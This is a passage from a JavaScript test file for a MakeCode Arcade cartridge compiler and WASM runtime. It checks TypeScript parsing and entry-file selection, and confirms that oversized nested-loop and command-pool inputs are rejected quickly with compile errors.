  for (const tc of deepCases) {
    const res = await compileCartridgeSource({
      systemId: "makecode-arcade",
      files: [{ path: "main.ts", content: tc.content }],
    });
    assert.equal(res.ok, false, `expected failure for ${tc.label}`);
    assert.equal(res.code, "compile_error", `expected compile_error for ${tc.label}, got ${res.code}`);
  }
});

test("TypeScript union/intersection type annotations, for..of loops, and multi-file entry selection (oracle: PXT-TS real-repo compatibility)", async () => {
  // 1. Union/intersection type annotations (`|` and `&`) & `for..of` loops compile and run cleanly in WASM.
  const tsWithTypesAndForOf = `
let p: Sprite | null = null
let scoreAcc: number | undefined = 0
for (let v of [10, 20, 30]) {
    scoreAcc += v
}
for (const k of kinds) {
    scoreAcc += 1
}
info.setScore(scoreAcc)
`;
  const rTypes = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: tsWithTypesAndForOf }],
  });
  assert.equal(rTypes.ok, true, rTypes.reason);
  assert.equal(parseArcadeBundle(rTypes.artifactBytes).ok, true);
  const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(adapter.load(rTypes.artifactBytes).ok, true);
  stepFrames(adapter, 0, 1);
  assert.equal(adapter.getGameState().score, 60);
  assert.equal(adapter.getDiagnostics().halted, false);

  // 2. [a_helper.ts, main.ts, pxt.json] with omitted entry prefers main.ts (score=99).
  const helperFiles = [
    { path: "a_helper.ts", content: "let helperVal = 1\ninfo.setScore(1)\n" },
    { path: "main.ts", content: "info.setScore(99)\n" },
    { path: "pxt.json", content: JSON.stringify({ name: "HelperFirst", files: ["main.ts", "a_helper.ts"] }) },
  ];
  const rAutoMain = await compileCartridgeSource({ systemId: "makecode-arcade", files: helperFiles });
  assert.equal(rAutoMain.ok, true, rAutoMain.reason);
  const adMain = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(adMain.load(rAutoMain.artifactBytes).ok, true);
  stepFrames(adMain, 0, 1);
  assert.equal(adMain.getGameState().score, 99, "omitted entry must prefer main.ts over a_helper.ts");

  // Explicit entry: "a_helper.ts" honors the explicit request (score=1).
  const rExplicitHelper = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: helperFiles,
    entry: "a_helper.ts",
  });
  assert.equal(rExplicitHelper.ok, true, rExplicitHelper.reason);
  const adHelper = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(adHelper.load(rExplicitHelper.artifactBytes).ok, true);
  stepFrames(adHelper, 0, 1);
  assert.equal(adHelper.getGameState().score, 1, "explicit entry='a_helper.ts' must be honored");

  // 3. [images.g.ts, pxt.json] without any program .ts file must fail closed with compile_error.
  const orphanGenerated = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [
      { path: "images.g.ts", content: "namespace myImages {}\n" },
      { path: "pxt.json", content: JSON.stringify({ name: "NoMain", files: ["images.g.ts"] }) },
    ],
  });
  assert.equal(orphanGenerated.ok, false, "[images.g.ts, pxt.json] without main.ts must fail closed");
  assert.equal(orphanGenerated.code, "compile_error");
});

test("MakeCode Arcade command budget guards nested for..of, quadratic onOverlap, and raw .mkcd CMD_POOL_CAP (oracle: makecode_arcade_core.zig CMD_POOL_CAP=8192)", async () => {
  const arr16 = `[${Array(16).fill("1").join(",")}]`;
  const buildNestedForOf = (depth, innerStmt) => {
    let body = innerStmt;
    for (let d = depth - 1; d >= 0; d--) {
      body = `for (const v${d} of ${arr16}) { ${body} }`;
    }
    return `${body}\n`;
  };

  // 1. 3-level, 5-level, and 6-level nested 16-element for..of loops (both with body and empty body)
  // must abort quickly (<100 ms) with compile_error (zero hang, zero OOM, no pool_exhausted artifact).
  const bombCases = [
    { label: "3-level 16^3 for..of with body", content: buildNestedForOf(3, "info.changeScoreBy(1)") },
    { label: "3-level 16^3 for..of empty body", content: buildNestedForOf(3, "") },
    { label: "5-level 16^5 for..of with body", content: buildNestedForOf(5, "info.changeScoreBy(1)") },
    { label: "5-level 16^5 for..of empty body", content: buildNestedForOf(5, "") },
    { label: "6-level 16^6 for..of with body", content: buildNestedForOf(6, "info.changeScoreBy(1)") },
    { label: "6-level 16^6 for..of empty body", content: buildNestedForOf(6, "") },
  ];
  for (const tc of bombCases) {
    const t0 = performance.now();
    const res = await compileCartridgeSource({
      systemId: "makecode-arcade",
      files: [{ path: "main.ts", content: tc.content }],
    });
    const elapsedMs = performance.now() - t0;
    assert.equal(res.ok, false, `${tc.label} must fail closed`);
    assert.equal(res.code, "compile_error", `${tc.label} expected compile_error, got ${res.code}`);
    assert.ok(elapsedMs < 100, `${tc.label} took ${elapsedMs.toFixed(1)} ms (must abort in <100 ms)`);
  }

  // 2. 40-sprite quadratic sprites.onOverlap(Player, Player, ...) with 6 commands must fail closed quickly.
  const spriteLines = [];
  for (let i = 0; i < 40; i++) {
    spriteLines.push(`let p${i} = sprites.create(img\`77\n77\`, SpriteKind.Player)`);
  }
  spriteLines.push(
    "sprites.onOverlap(SpriteKind.Player, SpriteKind.Player, function (a, b) {",
    "  info.changeScoreBy(1)",
    "  info.changeScoreBy(1)",
    "  info.changeScoreBy(1)",
    "  info.changeScoreBy(1)",
    "  info.changeScoreBy(1)",
    "  info.changeScoreBy(1)",
    "})",
  );
  const tOv0 = performance.now();
  const rOv = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: `${spriteLines.join("\n")}\n` }],
  });
  const ovMs = performance.now() - tOv0;
  assert.equal(rOv.ok, false, "40-sprite quadratic onOverlap must fail closed");
  assert.equal(rOv.code, "compile_error", `expected compile_error, got ${rOv.code}`);
  assert.ok(ovMs < 100, `quadratic onOverlap took ${ovMs.toFixed(1)} ms (must abort in <100 ms)`);

  // 3. Raw .mkcd with 8,200 commands fails closed (pool_exhausted), while 4,000 commands compiles & runs in WASM.
  const makeRawMkcd = (count, title) =>
    JSON.stringify({
      schema: "id.arcade-bundle/v1",
      title,
      sprites: {},
      onStart: Array.from({ length: count }, () => ({ op: "info.changeScore", by: 1 })),
      onUpdate: [],
    });

  const raw8200 = makeRawMkcd(8200, "Too Many Cmds");
  const rRaw8200 = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "too_many.mkcd", content: raw8200 }],
  });
  assert.equal(rRaw8200.ok, false, "raw .mkcd with 8,200 commands must fail closed");
  assert.equal(rRaw8200.code, "pool_exhausted");
  const vRaw8200 = validateCartridgeArtifact("makecode-arcade", new TextEncoder().encode(raw8200));
  assert.equal(vRaw8200.ok, false, "validateCartridgeArtifact must reject 8,200-cmd raw .mkcd");
  assert.equal(vRaw8200.code, "pool_exhausted");

  const raw4000 = makeRawMkcd(4000, "Valid 4000 Cmds");
  const rRaw4000 = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "ok_4000.mkcd", content: raw4000 }],
  });
  assert.equal(rRaw4000.ok, true, rRaw4000.reason);
  const ad4000 = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(ad4000.load(rRaw4000.artifactBytes).ok, true, "live WASM adapter.load must accept 4,000-cmd raw .mkcd");
  stepFrames(ad4000, 0, 1);
  assert.equal(ad4000.getGameState().score, 4000);
  assert.equal(ad4000.getDiagnostics().halted, false);

  // 4. 2-level 16x16 for..of (256 iterations) still compiles and computes score === 256 in live WASM.
  const twoLevelTs = buildNestedForOf(2, "info.changeScoreBy(1)");
  const rTwo = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: twoLevelTs }],
  });
  assert.equal(rTwo.ok, true, rTwo.reason);
  const adTwo = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(adTwo.load(rTwo.artifactBytes).ok, true);
  stepFrames(adTwo, 0, 1);
  assert.equal(adTwo.getGameState().score, 256);
  assert.equal(adTwo.getDiagnostics().halted, false);
});

test("Semicolon-less TypeScript type alias stops at newline (oracle: PXT-TS ASI type alias parsing)", async () => {
  const cases = [
    { label: "semicolon-less intersection type", content: "type X = A & B\ninfo.setScore(34)\n", expectedScore: 34 },
    { label: "semicolon-terminated intersection type", content: "type X = A & B;\ninfo.setScore(34)\n", expectedScore: 34 },
    { label: "multi-line union continuation type", content: "type Y = A |\n  B\ninfo.setScore(35)\n", expectedScore: 35 },
  ];
  for (const tc of cases) {
    const res = await compileCartridgeSource({
      systemId: "makecode-arcade",
      files: [{ path: "main.ts", content: tc.content }],
    });
    assert.equal(res.ok, true, `${tc.label}: ${res.reason}`);
    const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
    assert.equal(adapter.load(res.artifactBytes).ok, true, `${tc.label}: adapter.load failed`);
    stepFrames(adapter, 0, 1);
    assert.equal(adapter.getGameState().score, tc.expectedScore, `${tc.label}: expected score=${tc.expectedScore}`);
    assert.equal(adapter.getDiagnostics().halted, false);
  }
});

